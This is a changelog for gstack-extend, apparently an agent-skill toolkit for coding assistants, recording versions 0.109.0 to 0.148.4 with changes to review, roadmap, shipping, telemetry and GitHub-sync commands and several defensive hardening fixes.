# Changelog

All notable changes to this project will be documented in this file.

## [0.148.4] - 2026-12-05

### Changed

- Planning and roadmap commands, output, and configuration stay the same in this version.

## [0.148.3] - 2026-12-05

### Changed

- Roadmap commands, output, and configuration stay the same in this version.

## [0.148.2] - 2026-12-05

### Changed

- The compatibility catalog now pins the versions it records for workflow metrics.

## [0.148.1] - 2026-12-04

### Fixed

- `bin/review-state merge-check`, `bin/review-state doc-guard`, `bin/outside-review`, `bin/docs-ship`, `bin/secret-dispositions` and `bin/roadmap-audit` now read the repository they run in even when a Git hook or worktree wrapper exports `GIT_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE` or `GIT_COMMON_DIR`.

### Upgrade notes

- `bin/review-state merge-check` and `bin/review-state doc-guard` now ignore global and system Git configuration, as the other `bin/review-state` commands already do, so a checkout that relies on a global `safe.directory` entry is refused by them as well.

## [0.148.0] - 2026-12-04

### Added

- With `specialists=fold`, `/review-and-prep` now honors `delegate=red-team` and lists other requested delegate parts under `Delegate parts dropped:`.

### Upgrade notes

- A caller should run `grep -F 'specialists=fold; delegate=red-team'` against the installed skill before sending both values, because an older installation reads such a line as `none supplied`, and an orchestrator that parses relayed review policies must stop treating `specialists=fold` with `delegate=` as `policy-malformed`.

## [0.147.5] - 2026-12-04

### Fixed

- Stored run states with impossible cross-field lifecycle combinations now report `corrupt` and continue on the documented degraded path.
- The `full-review-record` command adds structured `ERROR` and `FIX` stderr lines for commit mismatches, Git failures, I/O refusals, and internal errors, and JSON-quotes late-source names outside `[A-Za-z0-9._/-]`.

### Upgrade notes

- The `merge-check` command now refuses a symlinked final `--evidence` directory component; stage a fresh real directory instead.
- The `full-review-record` Git tree checks now ignore inherited `GIT_*` environment variables, global Git config (including `safe.directory`), and Git replace objects.

## [0.147.4] - 2026-12-04

### Fixed

- `bin/roadmap-audit --scan-state` now computes `git_inferred_freshness` only from `In Progress` and `Current Plan` lines outside Markdown code fences, preventing false positives from inline `## Shipped` groups and fenced examples.
- The roadmap audit counts Git freshness only in active planning text, excluding fenced examples and multiline link titles.

## [0.147.3] - 2026-12-04

### Fixed

- The expected-setup-skills test helper now exports the `ExpectedSetupSkill` type.

## [0.147.2] - 2026-12-04

### Fixed

- `gstack-extend-telemetry` `start`, `finish`, `metrics begin`, and `derive` now strip inherited repository-routing `GIT_*` environment variables (such as `GIT_DIR`, `GIT_WORK_TREE`, `GIT_INDEX_FILE`, and `GIT_COMMON_DIR`) so telemetry and workflow metrics bind to the active checkout instead of an outer hook or worktree repository.
- Telemetry and workflow metrics now resolve the active checkout when a Git hook or wrapper supplies inherited repository-routing variables.

## [0.147.1] - 2026-12-04

### Fixed

- `roadmap-gh pull` now skips a relative `GSTACK_STATE_ROOT` or `GSTACK_HOME` when it picks its default staging directory, and `roadmap-gh doctor` lists trusted logins in the same normalized form that `plan` uses.

### Upgrade notes

- If you set a relative `GSTACK_STATE_ROOT` or `GSTACK_HOME`, `roadmap-gh pull` without `--staging-dir` may now write its staging files under the next absolute state root's project directory instead of the scratch fallback; pass `--staging-dir` to pin a location.

## [0.147.0] - 2026-12-04

### Added

- `roadmap-gh` has a mutation runner for project writes that records whether each mutation was sent, its terminal status, and any throttling or cooldown evidence.

### Fixed

- A mutation stays unsent until local proof shows it left the machine.
- A mutation whose HTTP response framing is incomplete is left unfinished.
- Primary rate-limit cooldown guidance is recognized, and the terminal status and throttling evidence stay on the mutation record.
- Ambiguous mutation evidence stays uncertain.

## [0.146.0] - 2026-12-03

### Added

- In mirror mode, `roadmap-gh plan` shows the repository visibility, the source commit, and a pacing estimate (`VISIBILITY`, `SOURCE` and `PACING` lines, with JSON `source` and `pacing`) plus a `missing_write_scope` blocker when the signed-in token cannot write, and `roadmap-gh doctor` adds `write-scope`, `trusted-viewer` and `map-tracking` checks.
- `roadmap-gh plan` shows repository visibility, input status, and pacing in mirror mode and flags listed scopes that block writes.
- `roadmap-gh doctor` checks write scopes, the trusted viewer, and whether Git ignores the sync ID map in mirror mode.

### Changed

- Scope recovery messages in `roadmap-gh` give a host-specific command for a person to run or name the token variable that needs replacement.

### Upgrade notes

- In mirror mode, a token whose listed scopes lack `project` now gives a `missing_write_scope` blocker in `roadmap-gh plan` and makes `roadmap-gh doctor` exit 1 until a person runs `gh auth refresh -h github.com -s project`.

## [0.145.1] - 2026-12-03

### Added

- Roadmap can write an issue ID map and lock its path while writing.

### Fixed

- An explicit map path is kept, an unchanged map is not rewritten, and temporary write files are removed.
- Invalid lock paths are refused, a refused write stays refused, new files follow the umask, and the lock uses the real path on disk.

## [0.145.0] - 2026-12-03

### Fixed

- Adopted issues stay in the plan state the planner returns.

## [0.144.0] - 2026-12-02

### Added

- Use `bin/roadmap-gh backend` to see the configured planning backend without calling GitHub.
- Mirror plans identify trusted issue adoptions and actionable blockers and bind the proposed operations to a `PLAN_ID`.
- Use `--discovery-pages` to adjust the read bound for mirror planning.
- The `localOnly` map list keeps designated work items out of mirror operations.

### Changed

- Plan text shows Group option work as `MANUAL` and defers Group field updates until the required options exist.

### Security

- The planner redacts GitHub read diagnostics before displaying them.

### Upgrade notes

- Incomplete and conflicting adoption plans are refused, and competing filed pointer claims are blocked.

## [0.143.0] - 2026-12-02

### Changed

- `/implement` now checks qualifying regression tests against the base and reports the result on the optional `Regression base check:` line.

### Upgrade notes

- Tools that read the `/implement` handoff will see the new optional `Regression base check:` line, and a `did not reproduce` result now ends that stage as `done-with-concerns`.

## [0.142.3] - 2026-12-02

### Changed

- `bin/roadmap-gh` now reads its backend setting, ID map and roadmap from the repository root when run from a subdirectory, no longer plans stale `docs/roadmap-future.md` bullets when `ROADMAP.md` also lists Future bullets, and refuses ambiguous recycled Track labels in `_blocked-by:` (`ambiguous_blocker`) and `pull` staging directories that another local user could replace (`unsafe_staging_dir`).
- `bin/roadmap-gh` now resolves the enclosing trusted Git worktree root once when run from a subdirectory and reads `CLAUDE.md`, the ID map, and roadmap files from that root.

### Fixed

- `bin/roadmap-gh plan` now projects only authoritative `ROADMAP.md` Future bullets on a split Future (ignoring `unmergedFutureArchive`) and refuses ambiguous recycled Track labels in `_blocked-by:` on active Tracks (`ambiguous_blocker`).

### Security

- `bin/roadmap-gh pull` now refuses staging paths under group- or world-writable non-sticky ancestors, foreign-owned ancestors or leaves, or symlinked staging paths (`unsafe_staging_dir`).

### Upgrade notes

- A roadmap whose active Track names a recycled shipped Track label in `_blocked-by:`, or a `pull` staging path under a directory other local users can modify, now stops with an error until the blocker is named by its canonical work-item ID or the staging directory moves somewhere private.

## [0.142.2] - 2026-12-02

### Upgrade notes

- No migration is required. Commands, output, and setup are unchanged.

## [0.142.1] - 2026-12-01

### Fixed

- Hardens `bin/roadmap-gh` input handling so diagnostic URL redaction fails closed on malformed credentials and remote helpers, marker scanning ignores comments inside outer comments or non-comment HTML constructs, Track heading duplicate detection uses the shared roadmap parser, and staging path checks refuse dangling or dot-normalized symlinks.

### Upgrade notes

- No migration is required. Staging paths that are dangling or dot-normalized symlinks are now refused, and diagnostic URL redaction fails closed on malformed credentials and remote helpers.

## [0.142.0] - 2026-12-01

### Added

- Adds an opt-in per-project plan-backend setting (defaulting to `files`) and the read-only `bin/roadmap-gh` command (`pull`, `plan`, and `doctor`) for inspecting GitHub Issues and Project fields without changing skills or files-mode behavior.

### Upgrade notes

- No action is required. The plan backend still defaults to `files`, and existing skills and files-mode behavior are unchanged.

## [0.141.1] - 2026-12-01

### Upgrade notes

- No action is required. Commands and documented behavior are unchanged.

## [0.141.0] - 2026-11-30

### Changed

- The documentation-audit merge guard now evaluates Overlap, Forward, and Reverse through `bin/review-state doc-guard` and saves the exact hit lists for named-risk review.

## [0.140.0] - 2026-11-30

### Fixed

- During `/ship-and-land` and `bin/deploy-config`, `bin/trailer-check` requires complete commit IDs and stops before updating the named branch when a Git read fails.

### Upgrade notes

- Pass complete commit IDs to `/ship-and-land`, `bin/trailer-check`, and `bin/deploy-config`. A failed Git read stops the named branch update.

## [0.139.1] - 2026-11-30

### Fixed

- A running stage can recover its pinned skill reference from local Git history when an upgrade changes or removes the live copy.

### Upgrade notes

- none expected; recovery reads the pinned skill reference from local Git history when an upgrade changes or removes the live copy, and existing stages keep their current reference while it is still present.

## [0.139.0] - 2026-11-30

### Changed

- /review-and-prep now decides a mechanical late base merge's named risk with the tested bin/review-state merge-check helper instead of agent-run Git commands.
- `/review-and-prep` uses `bin/review-state merge-check` to verify that a late base merge leaves the PR delta unchanged before carrying forward the documentation audit under a named risk.

### Upgrade notes

- none expected; the helper adds a normalized-diff comparison as defense in depth, and any helper failure declines reuse as command-failed, so reuse falls back to the extra audit or the owner stop.

## [0.138.0] - 2026-11-30

### Changed

- `/ship-and-land` now reads deploy settings from `AGENTS.md` when the agent host uses it or the project has no `CLAUDE.md`, stops asking again to create `TODOS.md` after you decline it once for a project, keeps an over-long receipt instead of stalling, and records every stopped run as a success in local telemetry.
- `/ship-and-land` keeps oversized protected receipt content and reports the overage.
- `/ship-and-land` preserves native receipt validation when it reuses a review.
- Full shipping runs produce their own documentation audit snapshot.
- Shipping stops record success in telemetry, and blocked exits record an error.
- Deploy discovery prefers the active host’s instruction file.
- An explicit `TODOS.md` decline persists for the project, including before a PR exists.

### Upgrade notes

- After you decline creating `TODOS.md` once, `/ship-and-land` stops offering it for that project on that machine until you ask for the file or delete the recorded decision it names.

## [0.137.1] - 2026-11-30

### Changed

- `/ship-and-land` keeps its release-only path when preparation ran under `full-suite=final` or the release adds a release-history row such as one in `docs/PROGRESS.md`, and on that path it no longer reruns the whole test suite after the release commit.
- The `/ship-and-land` release-only path verifies exact lane commands, reruns only an expired eligible lane, and requires preflight before pushing.
- `/ship-and-land` selects `FULL` after a base move or when release-only cannot satisfy Plan, untested-scope, or queue gates.
- `/ship-and-land` treats project release-history rows as release bookkeeping while keeping Acceptance rows in the version decision.

### Upgrade notes

- On the release-only path the native ship receipt no longer records a pregate result, so a reader of that field should read the `Ship and land` receipt, which cites preparation's verified pregate record and the final preflight record.

## [0.137.0] - 2026-11-30

### Added

- The stateless `bin/review-state lane-map` command compares saved pregate lane maps, and `/review-and-prep` uses it to evaluate narrowed pregate coverage.

## [0.136.0] - 2026-11-29

### Changed

- All 11 gstack-extend skills now move the interactive upgrade-flow steps behind a gated reference under `skills/references/gstack-extend-upgrade/by-hand-upgrade-flow.md` so spawned and unattended sessions skip loading them while interactive upgrades keep the same prompts and checks.
- Spawned and unattended starts skip the interactive upgrade reference across all 11 skills.
- The default preamble reports spawned and unattended sessions as `UPGRADE_SESSION=spawned` after the update check and before telemetry.

### Upgrade notes

- After pulling manually without rerunning setup, an older installed start command will not emit the spawned session-kind marker until setup refreshes it, though the inline spawned guard and reference defense-in-depth checks still skip interactive upgrades.

## [0.135.0] - 2026-11-29

### Changed

- `/review-and-prep` can now reuse review evidence and resume the external full-suite gate after verifying a caller-reported clean merge from the base branch.

## [0.134.3] - 2026-11-29

### Changed

- `/ship-and-land` now keeps its full receipts under a newly set absolute state root, beside its reviewer records, instead of falling back to a scratch directory.
- `/ship-and-land` now reads gstack-extend's own documents and helpers only from the install root its start command verified.

### Upgrade notes

- An install whose start command cannot verify its gstack-extend root now makes `/ship-and-land` treat that install's documents and helpers as missing, so rerun setup before shipping.

## [0.134.2] - 2026-11-29

### Upgrade notes

- This release only adds tests for partial review finding cycles and does not change any skill, command, or file you use.

## [0.134.1] - 2026-11-29

### Changed

- New filings from `/review-and-prep`, `/pair-review`, and `/full-review` go to individual `docs/todos/` files with developer or worker provenance, through `bin/todo-file`.

### Upgrade notes

- `/pair-review` and `/full-review` now commit newly filed entries under `docs/todos/` rather than appending to `TODOS.md`; existing `TODOS.md` entries remain supported by `/roadmap`, but any workflow or script checking only `TODOS.md` for new entries from those skills should inspect `docs/todos/` too.

## [0.134.0] - 2026-11-29

### Added

- `/docs-ship` can route a live-approved merge through a caller-owned executable when `GSTACK_EXTEND_MERGE_COMMAND` is set, with the GitHub CLI as the default when it is unset or empty.

### Upgrade notes

- Nothing changes unless `GSTACK_EXTEND_MERGE_COMMAND` is set; once it is set, a refusal by that command, or a value that is not an absolute path to an executable file, leaves the pull request unmerged with no fallback to the GitHub CLI.

## [0.133.1] - 2026-11-29

### Fixed

- `bin/review-state build record gate` can credit a narrowed pregate with only recognized secrets or timing warnings when the wrapper passes and at least one test lane is skipped.

## [0.133.0] - 2026-11-29

### Added

- Set `TOUCHFILES_INCLUDE_UNCOMMITTED=1` to include staged, unstaged, and untracked paths in test selection, while still keeping changed-file coverage. Selection reports name the active diff mode in `diffMode`. Runs that leave the variable unset behave as before.

## [0.132.0] - 2026-11-28

### Added

- Opted-in reviews can carry a documentation audit across a qualifying mechanical base merge, with the accepted risk recorded for the owner to veto.

### Changed

- Under doc-audit-gap=auto, a mechanical base merge that fails only the two-way merge guard, with an unchanged pull-request delta and no SPEC path on any side, now continues on the accepted documentation audit instead of a fresh audit or an owner question. The receipt reports it on a new Doc-audit named risk line, a veto line and the risks line of the pull-request body. Runs without doc-audit-gap=auto, and every other base change, behave exactly as before.

### Upgrade notes

- Callers already sending doc-audit-gap=auto get this behavior with no policy change. The accepted risk is that a file both sides changed, or a document on one side that names a path or contract the other side changed, is not re-read against the merged code. To keep today's decline, omit doc-audit-gap=auto, which also turns off its other reuse cases, or veto on the pull request. The handoff contract's named-risk section shows how to check an install for this behavior.

## [0.131.0] - 2026-11-28

### Added

- A new no-lane-needed entry stops at preflight before the external gate pause.

### Changed

- `/review-and-prep` can run only pregate preflight for eligible PR lane-map changes when an attested pass covers every selected and added test on the same head and tree.
- Pregate runs its ordinary selection when the base probe finds an unmapped file, a new dependency value names a non-test file, a platform lane lacks a recognized selection manifest, or the attested command misses tests added by runner expansion.
- When the head lane map prevents pregate narrowing, the receipt shows a fixed cause in brackets.

### Upgrade notes

- Narrowing saves the preparation rerun and its wait, and `/ship-and-land` still runs its own test gate.

## [0.130.0] - 2026-11-28

### Changed

- `/roadmap` now treats each Track's `_blocked-by:` line as its only launch order, so a Track may start once the Tracks it names have landed while Groups only show which Tracks can run together, and `bin/roadmap-pack` and `bin/roadmap-audit` list each Track's edges as `prerequisite` or `same-code`.

### Fixed

- The roadmap audit rejects Track dependency cycles that prevent it from checking same-code ordering.

### Upgrade notes

- After upgrading, `bin/roadmap-audit` reports a packing failure for a roadmap whose shared-file ordering lives only in a Group `_Depends on:` line until `/roadmap` writes that edge onto the later Track's `_blocked-by:` line, and a hand-written Group `_Depends on:` line no longer quiets an unordered-collision warning.

## [0.129.2] - 2026-11-28

### Fixed

- `/review-and-prep` now keeps recording its run state when a reviewer reports a severity label in any letter case, when a probe gate is recorded with its probe outcome word, when a narrowed pregate is recorded as narrowed, and when an earlier review pass was left open at finish, instead of falling back to inline receipts.
- The review-state helper accepts case variants of supported severity labels and records documented probe and narrowed-pregate outcomes.
- A refused prepared finish now identifies open passes and explains how to close them and retry without invalidating a published receipt.

## [0.129.1] - 2026-11-28

### Changed

- `/roadmap` no longer kills an entry marked `Deferred by: developer` under its manifestation gate, and each regeneration lists every killed entry by ID and source in its proposal summary, apply summary and commit message.
- Roadmap regeneration preserves developer-deferred entries and requires item-specific approval to kill them.
- Roadmap regeneration lists every killed entry by ID and source in its summary, commit body, and pull request handoff.

### Upgrade notes

- An existing entry that mentions a developer's deferral only in prose, without a `Deferred by: developer` line, is still judged by the manifestation gate.

## [0.129.0] - 2026-11-28

### Added

- Review-state exports now write `pass` `v:4` findings with `finding_key` and `finding_class` and `v:3` `finding-cycles` records to the local workflow-metrics ledger, while `gstack-extend-telemetry metrics read` exposes `finding_cycles` and keeps pre-change ledgers readable.

### Changed

- Derived review attempts now use pass v4 with nullable, path-free `finding_key` and `finding_class` fields.
- `gstack-extend-telemetry metrics read` returns the latest finding-cycle snapshot in `data.finding_cycles` and accepts older ledgers.

### Fixed

- Finding-cycle snapshots stay current when a review run resumes.

### Upgrade notes

- Older gstack-extend helpers reject `pass` `v:4` and `v:3` `finding-cycles` ledger lines as unsupported or malformed, so finish any in-progress review run before upgrading across versions.

## [0.128.0] - 2026-11-28

### Added

- Use `bin/todo-file` to file a TODO record with a fresh work-item ID, evidence, and explicit developer or worker provenance in `docs/todos/`.

## [0.127.0] - 2026-11-28

### Added

- After an upgrade, gstack-extend now shows a What's-new summary drawn from the changelog (or the commit log on a main-tracking install) and one row per host install, and its upgrade prompts follow upstream gstack's step order and wording.
- Use `setup --summary` to see which hosts were refreshed, skipped, or failed and how many skills were written.

### Changed

- The shared upgrade flow follows upstream gstack’s prompt order and shows What’s New from the installed release notes or main commit range.

### Fixed

- The updater emits `WHATS_NEW_RANGE` before a successful result and preserves the original commit range across setup retries.

### Upgrade notes

- The upgrade into this release still runs the previous updater and upgrade text, so that upgrade shows no What's-new or per-host summary; the next upgrade shows both.

## [0.126.0] - 2026-11-27

### Added

- `/implement` handoffs now include a `Verification:` block with `Ran:` and `Could not verify:` sub-lists, and `/review-and-prep` targets the listed `Could not verify:` entries first in its first review cycle.
- `/implement` handoffs now include a `Verification:` block listing checks that ran and checks that could not be verified.

### Changed

- `/review-and-prep` prioritizes valid `Could not verify:` entries in its first review cycle and continues to accept older handoffs.

## [0.125.0] - 2026-11-27

### Added

- Review continuations can carry forward earlier finding keys using a digest-verified state copy.

### Changed

- Stopped review receipts now report advisory counts for new, carried, repeated-premise, and unkeyed findings.

## [0.124.0] - 2026-11-27

### Changed

- Upgrades now follow tagged releases by default, so the update check offers the newest release tag and the updater installs exactly that tagged commit; a new `update_channel` setting of `main` keeps following every commit on main, and `setup` now warns when upstream gstack is not installed.
- Updates follow verified release tags by default, and `bin/config set update_channel main` keeps tracking `origin/main`.
- `setup` warns when upstream gstack is missing.

### Fixed

- `/gstack-extend-upgrade` reports no offer when `bin/update-check` is quiet.

### Upgrade notes

- The upgrade into this release still lands on the newest main commit through the previous updater, and later upgrades follow release tags unless the `update_channel` setting is `main`, so set it to `main` first if this install should keep tracking main.

## [0.123.0] - 2026-11-27

### Added

- `/review-and-prep refresh` with a `Cause: base_moved` line brings an already prepared or ready pull request current after its base branch moved, reviewing only what the merge changed instead of running a new full review.
- Run `/review-and-prep refresh` with `Cause: base_moved` to refresh a prepared pull request after its base moves.

### Changed

- A refresh may temporarily return a ready pull request to draft and sends changes to reviewed behavior back to full review.

### Upgrade notes

- A refresh may return a ready pull request to draft while it merges the base, and leaves it draft when the merge touches reviewed code so that a full review can run next.

## [0.122.0] - 2026-11-26

### Added

- `bin/roadmap-id` gains a one-time `migrate` subcommand that adds work-item IDs to existing planning records without changing their other text, and minting now also skips every ID found in the project's local Git history.
- `bin/roadmap-id migrate` assigns IDs to legacy planning records and supports `--dry-run` to preview the assignments.

### Changed

- `bin/roadmap-id mint` skips IDs found in local Git history, and both ID commands refuse shallow or unreadable history.
- A missing planning ID makes `WORK_ITEM_IDS` fail, and the audit points users to `bin/roadmap-id migrate`.

### Upgrade notes

- A planning record without a work-item ID now fails the roadmap audit instead of warning, so run the `migrate` subcommand of `bin/roadmap-id` once in each project after upgrading, and expect minting and migration to refuse a shallow clone until its full history is fetched.

## [0.121.0] - 2026-11-26

### Changed

- `/roadmap` now splits cards that change existing code paths into one-task Tracks while allowing 0-to-1 new-module work and same-file sequential work to stay whole, and lists each split or kept-whole card with its reason in the proposal `## Summary`.
- `/roadmap` defaults to one-task Tracks for existing-code changes, allows cohesive new modules and same-file work to stay together when appropriate, and reports its sizing decisions in the proposal Summary.

## [0.120.0] - 2026-11-25

### Changed

- `/review-and-prep` now writes machine-generated intake records (recorded test gaps under `test-gaps=record`, base-only issues under `blocking=shown`, and review-filed follow-ups) as one Markdown file per record under `docs/todos/` named by its `wi-` work-item ID instead of appending to `docs/TODOS.md`, while `/roadmap`, `bin/roadmap-audit`, and `bin/roadmap-id` read, validate, reserve IDs across, and drain both `docs/TODOS.md` and `docs/todos/`.
- `/review-and-prep` writes each machine-generated follow-up to its own Markdown file under `docs/todos/`.
- `/roadmap` reads both inboxes and removes drained intake files in the same commit that places their records.
- `bin/roadmap-audit` reports unexpected intake entries by path, and `bin/roadmap-id mint` reserves IDs from intake filenames and record bodies.

### Upgrade notes

- Tools or workflows that read machine-generated review follow-ups from `docs/TODOS.md` alone should also read `docs/todos/` per the `intake-files/v1` contract in `docs/source-tag-contract.md`; existing hand-written `docs/TODOS.md` entries and repositories without `docs/todos/` continue working without migration.

## [0.119.0] - 2026-11-25

### Changed

- `/full-review` now includes an implicit-state-machine lens backed by a read-only `bin/full-review-state-machines` pre-scanner for Python and TypeScript/JavaScript that classifies confirmed findings as `make explicit now`, `make explicit later`, or `plain check` using existing severities.
- `/full-review` now gives the Reviewer and Consistency Auditor implicit state-machine candidates and uses the labels `[make explicit now]`, `[make explicit later]`, and `[plain check]` for their findings.
- `bin/full-review-state-machines` reports candidate sites in Python, TypeScript, and JavaScript as text or JSON.

## [0.118.0] - 2026-11-25

### Changed

- Planning-file readers (`bin/roadmap-audit`, `bin/roadmap-pack`, and `bin/roadmap-touches`) now use the pinned `marked` runtime dependency in `package.json` to lex Markdown block structure instead of hand-written fence scanners.
- The planning commands now use the pinned `marked` Markdown parser, which `setup` installs during installation and upgrade.

### Upgrade notes

- Existing checkouts updated without `/gstack-extend-upgrade` or `setup` must run `setup` to install the new `marked` runtime dependency before invoking planning or onboarding commands.
- Run `setup --host auto` after a manual Git pull to install the new planning dependency.

## [0.117.0] - 2026-11-25

### Added

- Every `TODOS.md` entry, Future bullet, active `ROADMAP.md` Track card and shipped Track record now carries an immutable `wi-` hex work-item ID, `_blocked-by:` accepts work-item IDs alongside legacy Track labels, and `docs/source-tag-contract.md` plus `docs/compatibility.md` publish the grammar as a stable compatibility surface.
- Planning skills assign stable work-item IDs to new entries and cards, and `bin/roadmap-id mint` reserves IDs across the current planning files.

### Changed

- `bin/roadmap-audit` warns about missing legacy IDs and reports malformed and duplicate IDs as failures.
- `_blocked-by:` accepts work-item IDs alongside Track labels and preserves ID references during renumbering.

### Upgrade notes

- Existing repositories whose planning documents lack work-item IDs will report audit findings under the new `WORK_ITEM_IDS` check in `bin/roadmap-audit` until they run the idempotent one-time migration provided by `bin/roadmap-id`.

## [0.116.2] - 2026-11-24

### Changed

- Advisory `upstream-check` reports drift when the qualified display-path formatter changes.

### Fixed

- Secret dispositions resolve upstream-quoted paths and refuse ambiguous matches.

## [0.116.1] - 2026-11-24

### Fixed

- Re-anchored pregate narrowing to gstack 1.103.0.0 so narrowed preflight runs work again on Claude Code and Codex installations.
- Pregate narrowing recognizes the gstack 1.103.0.0 check registry on Claude Code and Codex.
- Older gstack registries that omit `policyFloorCheck` use ordinary pregate after an accepted external pass.

### Upgrade notes

- Installations on gstack older than 1.103.0.0 will report pregate-narrowing anchor drift and keep pregate narrowing inactive until gstack is upgraded.

## [0.116.0] - 2026-11-24

### Added

- Telemetry now detects Antigravity sessions and classifies by-hand Antigravity runs as `user-directed` (`terminal-session`), adding `antigravity` as a compatible addition to the `agent` enum in `docs/stage-runs.schema.json` while leaving existing ledger rows unchanged.
- Stage-run telemetry now records Antigravity provenance and qualifies by-hand runs from the first transcript line.
- The version 4 stage-run schema and the `--agent` flag now accept `antigravity`.

### Upgrade notes

- Consumers validating `stage-runs` rows against a pinned or vendored copy of `docs/stage-runs.schema.json` should update that copy before ingesting `agent: "antigravity"` rows, and automated scripts invoking `agy -p` or stream-JSON print mode must set `GSTACK_EXTEND_RUN_MODE=orchestrated` (or another orchestration signal) so those runs are not classified as `user-directed`.

## [0.115.1] - 2026-11-24

### Fixed

- Restored the delegable part-list clause for review-policy delegation, including adversarial and red-team, to the core `skills/review-and-prep.md` skill so callers inspecting the loaded skill file see every supported part again.
- Callers can discover `adversarial` and `red-team` delegation support from the installed `/review-and-prep` skill.

## [0.115.0] - 2026-11-23

### Changed

- Grok Build stage telemetry labels qualified interactive terminal and host-app sessions as `user-directed` with the `terminal-session` source.

### Fixed

- Malformed Grok launch evidence is rejected.

### Upgrade notes

- Grok Build by-hand runs now classify as `user-directed` (`terminal-session`) from `prompt_context.json` and `summary.json`, while Antigravity (`agy`) and non-orchestrated `review-state derive` rows remain documented as `unknown` (`no-harness`) and existing ledger rows are not rewritten.

## [0.114.0] - 2026-11-23

### Changed

- The `/roadmap`, `/ship-and-land`, and `/pair-review` skills now load conditional instructions from verified reference files in the installed checkout.

### Fixed

- Scoped documentation rules stay reachable in full ship runs.
- Greptile settings are verified at every applicable push.
- Reference entry points stay available, and workflow holds remain in place.

### Upgrade notes

- A missing or stale required reference stops the affected workflow and prints recovery instructions.

## [0.113.0] - 2026-11-23

### Added

- The `preamble` command adds `--ref` for digest-verified skill reference reads.

### Changed

- `/review-and-prep` loads conditional instructions on demand and continues with partial capture when an optional metrics reference is unavailable.

### Fixed

- Review workflow gates stay in force across skill reference reads, and gate instructions load before they are first used.
- The cycle-cap hold stays in the draft body, and other review holds remain when a skill reference read fails.
- Skill reference output stays within the measured read budget.

## [0.112.2] - 2026-11-23

### Added

- `bin/roadmap-audit`, `bin/roadmap-pack` and `bin/outside-review` now accept `--help` and `-h`.

### Changed

- `setup`, `gstack-extend init` and every Bun-backed `bin/` launcher now refuse to run when Bun is missing or older than 1.3.3, printing one line that names the fix instead of a raw shell error.
- `gstack-extend init` checks Bun before writing anything, so a refused init leaves no partial project and no registry entry, while `--dry-run` warns instead of refusing.
- gstack-extend's own registry entry now records `version_scheme` as `3-digit`, while consumer projects keep `4-digit`.

### Upgrade notes

- Bun 1.3.3 is now the minimum for both running and developing gstack-extend, so older Bun installs must be upgraded before setup or any launcher will run.

## [0.112.1] - 2026-11-23

### Changed

- `/review-and-prep` now writes the `Greptile:` line of its receipt and of its `/ship-and-land` prompt from fixed wording, so a completed review always reads `findings dispositioned in the receipt, so triage only newer feedback` whatever the reviewing agent wrote.
- After a no-response Greptile request ends in a recorded user decision, the unverified `Greptile:` value keeps that decision reference and then ends with the usual `that request used the PR's one run` wording.

### Fixed

- When a paused run has an unrecognized Greptile value, `/review-and-prep` resumes the recorded segment, corrects the gate, and checkpoints the pause again before rendering the receipt.

### Upgrade notes

- A review run recorded before this release whose `Greptile:` value does not start with one of the published status forms gets a render refusal, and the skill then records the Greptile gate again before rendering.

## [0.112.0] - 2026-11-23

### Added

- Under `doc-audit-gap=auto` with `full-suite=external` and `post-audit=classify`, `/review-and-prep` now classifies changes since an accepted documentation audit before spending a re-audit attempt and reuses the earlier audit without asking when no audited document and no user-visible text changed.

### Changed

- /review-and-prep can reuse a current documentation audit before spending the remaining re-audit when the opt-in policy is active and the audited documents and user-visible behavior still match.
- When early reuse preserves the remaining re-audit, review preparation records the reuse reason in the receipt and a documentation REUSE decision when metrics capture is active.

### Fixed

- A blocked or failed documentation re-audit takes the existing stop when any re-audit in the run recorded an open or confirmed documentation discrepancy.

### Upgrade notes

- Under that same opt-in policy, a blocked or failed documentation re-audit now falls back to that classification and reuses the earlier accepted audit without asking when nothing audited and no user-visible text changed, while runs without `doc-audit-gap=auto` keep their existing behavior.

## [0.111.0] - 2026-11-22

### Added

- In interactive sessions, `/plan-track` resolves an unambiguous roadmap Track selector from active roadmap sections without `CARD_FILE`, and names default plans from multi-card files using the Track ID and title slug while keeping strict `NAME: value` inputs when `GSTACK_SESSION_KIND` is `spawned` or `unattended`.
- Interactive `/plan-track` accepts a Track selector from the active roadmap.

### Changed

- Default plan filenames for multi-card files include the Track ID and title.

### Upgrade notes

- When `GSTACK_SESSION_KIND` is `spawned` or `unattended`, `/plan-track` still requires strict `NAME: value` inputs, and the roadmap Track selector is resolved only in interactive sessions.

## [0.110.1] - 2026-11-22

### Fixed

- `/roadmap` now prints its initial audit to stdout and places scratch files in the per-project proposal directory or `~/scratch/` instead of fixed `/tmp/` paths, so it runs without stalling when `/tmp` is read-only.
- `/roadmap` prints its first audit to stdout and uses per-run scratch paths for draft tracks and rename maps.

## [0.110.0] - 2026-11-22

### Changed

- With quota enabled, the retired Cursor quota commands and flags exit with usage status 2.
- `gstack-extend doctor quota` omits `unsettled_cursor_rows` from its v1 JSON.
- Existing quota stores load and unfiltered `gstack-extend quota runs` can show stored Cursor rows.
- New telemetry ignores Cursor markers and `--agent cursor`, and historical Cursor rows remain valid.
- Telemetry helper lookup drops the former Cursor and OpenCode default directories.

### Removed

- Removed the Cursor quota reader, cost accounting, and settlement paths (removing `gstack-extend quota settle`, `--cursor-projects-dir`, `--agent cursor`, `--pool cursor` and `cursor:*`, `gstack-extend quota probe cursor`, and `unsettled_cursor_rows` in `gstack-extend quota doctor`), and stopped classifying new telemetry runs as Cursor (removing `--agent cursor`, `CURSOR_CONVERSATION_ID` fingerprinting, `CURSOR_SDK_REASONS`, and gstack helper lookup under `~/.config/opencode/skills/gstack/bin` and `~/.cursor/skills/gstack/bin`).

### Upgrade notes

- Under the 0.x policy this is an incompatible CLI change because `gstack-extend quota settle`, `gstack-extend quota probe cursor`, `--cursor-projects-dir`, `--agent cursor`, and `--pool cursor` now exit with status 2, and telemetry `--agent cursor` is ignored as an invalid harness; existing quota stores and historical telemetry rows carrying `cursor` still load and validate without error under schema version 4, with stored Cursor quota runs listed verbatim as stored in `gstack-extend quota runs` and omitted from aggregation, interval calculation, or settlement.

## [0.109.1] - 2026-11-22

### Fixed

- `/review-and-prep` and `bin/upstream-check` now accept both the Claude and Codex `adversarial-pass` dispatch wordings in gstack `1.102.2.0`, restoring delegated adversarial review and first-cycle overlap on Codex while keeping anchor-changed fallback when neither wording matches.
- Review preparation and the upstream checker now accept either the Claude or Codex wording for the adversarial dispatch anchor.

## [0.109.0] - 2026-11-22

### Removed

- Cursor and OpenCode are retired as skill install hosts.

### Changed

- `setup` and `bin/update-check` report leftover Cursor and OpenCode skill copies and give cleanup guidance.
